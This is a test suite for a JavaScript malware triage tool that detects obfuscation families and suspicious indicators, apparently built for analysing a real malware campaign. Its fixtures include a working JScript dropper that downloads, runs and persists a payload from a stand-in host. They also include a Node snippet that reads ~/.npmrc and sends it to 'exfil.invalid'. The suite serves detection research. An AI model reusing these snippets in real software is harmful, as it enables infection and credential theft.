import { test } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, readFileSync } from 'node:fs';
import JavaScriptObfuscator from 'javascript-obfuscator';
import { ingestPath } from '../../src/ingest/index.ts';
import { triage } from '../../src/triage/index.ts';
import type { ObfuscationFamilyId, TriageResult } from '../../src/types.ts';

const fams = (r: TriageResult): ObfuscationFamilyId[] => r.families.map((f) => f.id);
const ids = (r: TriageResult): string[] => r.indicators.map((i) => i.id);
const top = (r: TriageResult): ObfuscationFamilyId => r.families[0]!.id;

const WSH = `var sh = new ActiveXObject("WScript.Shell");
var url = "http://dropper.invalid/payload.exe";
var http = new ActiveXObject("MSXML2.XMLHTTP"); http.open("GET", url, false); http.send();
var st = new ActiveXObject("ADODB.Stream"); st.Type = 1; st.Open(); st.Write(http.responseBody);
st.SaveToFile(sh.ExpandEnvironmentStrings("%TEMP%") + "\\\\p.exe", 2);
sh.Run("cmd /c start %TEMP%\\\\p.exe", 0, false);
sh.RegWrite("HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\upd", "p.exe");`;

const NODE = `const os = require('os'); const fs = require('fs'); const { execSync } = require('child_process');
const home = os.homedir(); const npmrc = fs.readFileSync(home + '/.npmrc', 'utf8');
const who = execSync('whoami').toString(); const https = require('https');
const req = https.request({ hostname: 'exfil.invalid', path: '/c', method: 'POST' }); req.write(JSON.stringify({ npmrc, who })); req.end();
module.exports = { ok: true };`;

// ---------------------------------------------------------------- javascript-obfuscator fixtures

for (const [label, opts] of [
  ['light', { stringArray: true, stringArrayThreshold: 1, rotateStringArray: true }],
  ['rc4', { stringArray: true, stringArrayThreshold: 1, rotateStringArray: true, stringArrayEncoding: ['rc4'], stringArrayWrappersCount: 2 }],
  ['heavy', { compact: true, controlFlowFlattening: true, deadCodeInjection: true, stringArray: true, stringArrayThreshold: 1, stringArrayEncoding: ['base64'], splitStrings: true, selfDefending: true, debugProtection: true, transformObjectKeys: true }],
] as const) {
  for (const [name, src] of [['wsh', WSH], ['node', NODE]] as const) {
    test(`obfuscator-io: ${name}/${label}`, () => {
      const code = JavaScriptObfuscator.obfuscate(src, { ...opts, seed: 1 } as Parameters<typeof JavaScriptObfuscator.obfuscate>[1]).getObfuscatedCode();
      const r = triage(code);
      assert.equal(top(r), 'obfuscator-io', JSON.stringify(r.families));
      const m = r.families[0]!;
      assert.ok(m.confidence >= 0.6, String(m.confidence));
      assert.equal(m.unsupported, false);
      assert.ok(m.evidence.some((e) => /rotator|string-array/.test(e)));
    });
  }
}

test('obfuscator-io debugProtection/selfDefending visible when strings are not encoded', () => {
  // With stringArrayEncoding (base64/rc4) these markers live encoded in the string array and only show up
  // after deobfuscation (the pipeline re-triages deobfuscated layers).
  const code = JavaScriptObfuscator.obfuscate(WSH, { stringArray: true, stringArrayThreshold: 1, selfDefending: true, debugProtection: true, seed: 3 }).getObfuscatedCode();
  const r = triage(code);
  assert.equal(top(r), 'obfuscator-io');
  assert.ok(ids(r).includes('anti-debug'), JSON.stringify(r.indicators));
  assert.ok(ids(r).includes('self-defending'), JSON.stringify(r.indicators));
});

// ---------------------------------------------------------------- hand-made families

test('dictionary-packer (Stage 1 shape)', () => {
  const code = `function s8(x){return dec(x)} var r8={'g':1,'h':2};
var u8=s8(r8['g'])['slice'](0,11),v8=s8[u8],w8=v8('',s8(r8['h'])),x8=w8(s8(3));v8('',x8)(1);`;
  const r = triage(code);
  assert.ok(fams(r).includes('dictionary-packer'), JSON.stringify(r.families));
  const m = r.families.find((f) => f.id === 'dictionary-packer')!;
  assert.ok(m.confidence >= 0.8);
  assert.ok(m.evidence.some((e) => e.includes("v8('',x)(…)")));
});

test('function-wrapper', () => {
  const body = 'var a = 1; ' + 'a = a + 1; '.repeat(40) + 'return a;';
  const r = triage(`Function("eTyqmr", ${JSON.stringify(body)})("x");`);
  assert.equal(top(r), 'function-wrapper');
  assert.ok(r.families[0]!.confidence >= 0.9);
  assert.match(r.families[0]!.evidence[0]!, /Function\("eTyqmr",<\d+ chars>\)/);
  const r2 = triage(`var f = new Function(${JSON.stringify(body)}); f();`);
  assert.ok(fams(r2).includes('function-wrapper'));
  // short bodies are not a wrapper
  assert.ok(!fams(triage('var f = Function("a", "return a+1"); f(2);')).includes('function-wrapper'));
});

test('eval-packer (Dean Edwards p,a,c,k,e,d)', () => {
  const code = `eval(function(p,a,c,k,e,d){e=function(c){return c};if(!''.replace(/^/,String)){while(c--){d[c]=k[c]||c}k=[function(e){return d[e]}];e=function(){return'\\\\w+'};c=1};while(c--){if(k[c]){p=p.replace(new RegExp('\\\\b'+e(c)+'\\\\b','g'),k[c])}}return p}('0 1=2;',3,3,'var|x|5'.split('|'),0,{}))`;
  const r = triage(code);
  assert.equal(top(r), 'eval-packer');
  assert.ok(r.families[0]!.confidence >= 0.9);
});

test('jsfuck', () => {
  const code = Array.from({ length: 40 }, () => '(![]+[])[+[]]').join('+');
  const r = triage(code);
  assert.equal(top(r), 'jsfuck');
  assert.equal(r.families[0]!.unsupported, true);
});

test('aaencode', () => {
  const code = `ﾟωﾟﾉ= /｀ｍ´）ﾉ ~┻━┻   //*´∇｀*/ ['_']; o=(ﾟｰﾟ)  =_=3; c=(ﾟΘﾟ) =(ﾟｰﾟ)-(ﾟｰﾟ); (ﾟДﾟ) =(ﾟΘﾟ)= (o^_^o)/ (o^_^o);(ﾟДﾟ)={ﾟΘﾟ: '_' ,ﾟωﾟﾉ : ((ﾟωﾟﾉ==3) +'_') [ﾟΘﾟ] ,ﾟｰﾟﾉ :(ﾟωﾟﾉ+ '_')[o^_^o -(ﾟΘﾟ)] ,ﾟДﾟﾉ:((ﾟｰﾟ==3) +'_')[ﾟｰﾟ] };`;
  const r = triage(code);
  assert.ok(fams(r).includes('aaencode'), JSON.stringify(r.families));
  assert.equal(r.families.find((f) => f.id === 'aaencode')!.unsupported, true);
});

test('jjencode', () => {
  const code = `$=~[];$={___:++$,$$$$:(![]+"")[$],__$:++$,$_$_:(![]+"")[$],_$_:++$,$_$$:({}+"")[$],$$_$:($[$]+"")[$],_$$:++$,$$$_:(!""+"")[$]};$.$_=($.$_=$+"")[$.$_$]+($._$=$.$_[$.__$]);`;
  const r = triage(code);
  assert.equal(top(r), 'jjencode');
  assert.equal(r.families[0]!.unsupported, true);
  const custom = triage(code.replace(/\$/g, 'Q'));
  assert.equal(top(custom), 'jjencode');
});

test('js-confuser (generator/with CFF + one hot decoder + integrity regex)', () => {
  const parts: string[] = ['function D(n){return String(n)}'];
  for (let i = 0; i < 4; i++) {
    parts.push(`function* g${i}(a,b){var s=${i};while(a+b+s!==-0x5)with(o${i}||o${i})switch(s){case 0:s=1;yield D(0x${i}1);break;case 1:s=-0x5-a-b;break}}`);
  }
  parts.push('var x=[' + Array.from({ length: 120 }, (_, i) => `D(0x${i.toString(16)})`).join(',') + '];');
  parts.push('var ok=f.toString().replace(/ |\\n|;|,|\\{|\\}|\\(|\\)|\\.|\\[|\\]/g,"");');
  const r = triage(parts.join('\n'));
  assert.equal(top(r), 'js-confuser', JSON.stringify(r.families));
  assert.equal(r.families[0]!.unsupported, true);
  assert.ok(ids(r).includes('integrity-check'));
});

test('state-machine (inz-style while(f(s)!==K) switch(f(s)))', () => {
  const cases = Array.from({ length: 80 }, (_, i) => `case ${i}:s=${i + 1};break;`).join('');
  const code = `function f(s){return s}var s=0;while(f(s)!==-0x235)switch(f(s)){${cases}default:s=-0x235}`;
  const r = triage(code);
  assert.equal(top(r), 'state-machine', JSON.stringify(r.families));
  assert.equal(r.families[0]!.unsupported, true);
  // an ordinary small switch loop is not a machine
  assert.ok(!fams(triage('var i=0;while(i<3){switch(i){case 0:i++;break;default:i++}}')).includes('state-machine'));
});

test('charcode-arith', () => {
  const code = Array.from({ length: 8 }, (_, i) => `s += String.fromCharCode(k[${i}] ^ 0x${(i + 17).toString(16)}, (a*3)-${i});`).join('\n');
  const r = triage(code);
  const m = r.families.find((f) => f.id === 'charcode-arith');
  assert.ok(m, JSON.stringify(r.families));
  assert.equal(m.unsupported, false);
});

test('cc-on + jscript dialect', () => {
  const r = triage('/*@cc_on @if (@_jscript_version >= 5) var x = new ActiveXObject("WScript.Shell"); @end @*/');
  assert.ok(fams(r).includes('cc-on'));
  assert.equal(r.dialect, 'jscript');
});

test('plain code -> none; minified bundle -> minified', () => {
  const r = triage(NODE);
  assert.deepEqual(fams(r), ['none']);
  const min = Array.from({ length: 200 }, (_, i) => `function a${i}(b,c){return b+c*${i}}`).join(';');
  assert.deepEqual(fams(triage(min)), ['minified']);
});

// ---------------------------------------------------------------- indicators

test('indicators: anti-debug, dynamic-require, env-gating, hex-escaped, padding, very-long-line, high-entropy', () => {
  const hex = Array.from({ length: 12 }, (_, i) => `"\\x41\\x42${i}"`).join(',');
  const b64 = Buffer.from(Array.from({ length: 300 }, (_, i) => (i * 97 + 13) & 0xff)).toString('base64');
  const code =
    '\t'.repeat(300) +
    `setInterval(function(){debugger;},100); var m = require(name + "x"); if (process.platform !== "win32" || os.hostname() === "sandbox") process.exit(0);` +
    `var h = [${hex}]; var blob = "${b64}"; var pad = 1;` +
    ' '.repeat(500) +
    'var hidden = 2;' +
    'x'.repeat(10_000).replace(/x/g, ' ') +
    'var y = 1;';
  const r = triage(code);
  for (const id of ['anti-debug', 'dynamic-require', 'env-gating', 'hex-escaped-strings', 'whitespace-padding', 'very-long-line', 'high-entropy-strings']) {
    assert.ok(ids(r).includes(id), `${id} missing: ${JSON.stringify(ids(r))}`);
  }
});

test('parse errors are reported, triage still works', () => {
  const r = triage('var a = ; while(!![]){try{parseInt(x);a.push(a.shift())}catch(e){}}');
  assert.ok(ids(r).includes('parse-error'));
  assert.equal(r.stats.size, 67);
});

// ---------------------------------------------------------------- dialect + stats

test('dialect detection and hint', () => {
  assert.equal(triage(WSH).dialect, 'jscript');
  assert.equal(triage(NODE).dialect, 'node');
  assert.equal(triage('document.getElementById("a").innerHTML = navigator.userAgent;').dialect, 'browser');
  assert.equal(triage('var a = 1 + 2;').dialect, 'unknown');
  assert.equal(triage('var a = 1 + 2;', { dialectHint: 'jscript' }).dialect, 'jscript');
  assert.equal(triage(NODE, { dialectHint: 'browser' }).dialect, 'browser');
  assert.equal(triage('var a = 1;', { name: 'x.hta' }).dialect, 'jscript');
  // XMLHttpRequest with WScript is still jscript
  assert.equal(triage('var x = new ActiveXObject("MSXML2.XMLHTTP"); WScript.Echo(1);').dialect, 'jscript');
});

test('stats', () => {
  const r = triage('var a = "hello";\nvar bb = "x";\r\nz');
  assert.equal(r.stats.size, 33);
  assert.equal(r.stats.lines, 3);
  assert.equal(r.stats.maxLineLength, 16);
  assert.ok(r.stats.entropy > 2 && r.stats.entropy < 5);
  assert.equal(r.stats.stringLiteralRatio, Math.round((6 / 33) * 1000) / 1000);
  const e = triage('');
  assert.equal(e.stats.size, 0);
  assert.equal(e.stats.entropy, 0);
});

test('performance: ~1 MB obfuscated input triaged quickly (generous bound)', () => {
  const unit = JavaScriptObfuscator.obfuscate(NODE, { stringArray: true, stringArrayThreshold: 1, rotateStringArray: true, seed: 2 }).getObfuscatedCode();
  const code = Array.from({ length: Math.ceil(1_000_000 / unit.length) }, (_, i) => `(function(){${unit}})(${i});`).join('\n');
  triage(code); // warm-up (JIT, raw-transfer buffers)
  const t0 = performance.now();
  const r = triage(code);
  const ms = performance.now() - t0;
  assert.equal(top(r), 'obfuscator-io');
  assert.ok(ms < 1000, `${ms.toFixed(0)} ms for ${(code.length / 1e6).toFixed(2)} MB`);
});

// ---------------------------------------------------------------- real corpus (skipped when absent)

const CAMPAIGN = '/home/nym/Downloads/fullCampaign';
const STAGE1 = '/mnt/samplestore/b02a81974810532fff8f76903e09b20431857bfaff00f2473421f4a4fb8162b5';
const KEYS = ['ThZG+0jfXE6VAGOJ', 'y-p_>d$0B&@^1aQk', 'q4FZkxX{!h,Sr3=@'];
const RAT_LAYER = new URL('../../../../spike/out/unwrap/cb/layer0.Function.js', import.meta.url).pathname;

async function triagePath(p: string): Promise<TriageResult> {
  const r = await ingestPath(p, { candidateKeys: KEYS });
  assert.equal(r.error, undefined);
  const s = r.scripts[0]!;
  return triage(s.code, { dialectHint: s.dialectHint, name: r.name });
}

test('real: Stage 1 -> obfuscator-io + dictionary-packer, padding, node', async (t) => {
  if (!existsSync(STAGE1)) return t.skip(`missing ${STAGE1}`);
  const r = await triagePath(STAGE1);
  assert.ok(fams(r).includes('obfuscator-io'), JSON.stringify(r.families));
  assert.ok(fams(r).includes('dictionary-packer'), JSON.stringify(r.families));
  assert.ok(r.families.find((f) => f.id === 'dictionary-packer')!.evidence.some((e) => e.includes("v8('',")));
  assert.ok(ids(r).includes('whitespace-padding'));
  assert.equal(r.dialect, 'node');
});

test('real: boot (decrypted) -> obfuscator-io', async (t) => {
  const p = `${CAMPAIGN}/s4/boot.raw`;
  if (!existsSync(p)) return t.skip(`missing ${p}`);
  const r = await triagePath(p);
  assert.equal(top(r), 'obfuscator-io');
});

test('real: clb body (decrypted cb.raw) -> function-wrapper', async (t) => {
  const p = `${CAMPAIGN}/s4/cb.raw`;
  if (!existsSync(p)) return t.skip(`missing ${p}`);
  const r = await triagePath(p);
  assert.equal(top(r), 'function-wrapper');
  assert.match(r.families[0]!.evidence[0]!, /Function\("eTyqmr",<153570 chars>\)/);
});

test('real: s4/js.raw (inz) -> state-machine, unsupported', async (t) => {
  const p = `${CAMPAIGN}/s4/js.raw`;
  if (!existsSync(p)) return t.skip(`missing ${p}`);
  const r = await triagePath(p);
  assert.equal(top(r), 'state-machine');
  assert.equal(r.families[0]!.unsupported, true);
});

test('real: npm-migrate -> none, node', async (t) => {
  const p = `${CAMPAIGN}/s4/npm-migrate.raw`;
  if (!existsSync(p)) return t.skip(`missing ${p}`);
  const r = await triagePath(p);
  assert.ok(top(r) === 'none' || top(r) === 'minified', JSON.stringify(r.families));
  assert.equal(r.dialect, 'node');
});

test('real: RAT inner layer (sandbox capture) -> js-confuser, unsupported', (t) => {
  if (!existsSync(RAT_LAYER)) return t.skip(`missing ${RAT_LAYER}`);
  const r = triage(readFileSync(RAT_LAYER, 'utf8'));
  assert.equal(top(r), 'js-confuser', JSON.stringify(r.families));
  assert.equal(r.families[0]!.unsupported, true);
  assert.ok(!fams(r).includes('obfuscator-io'));
});
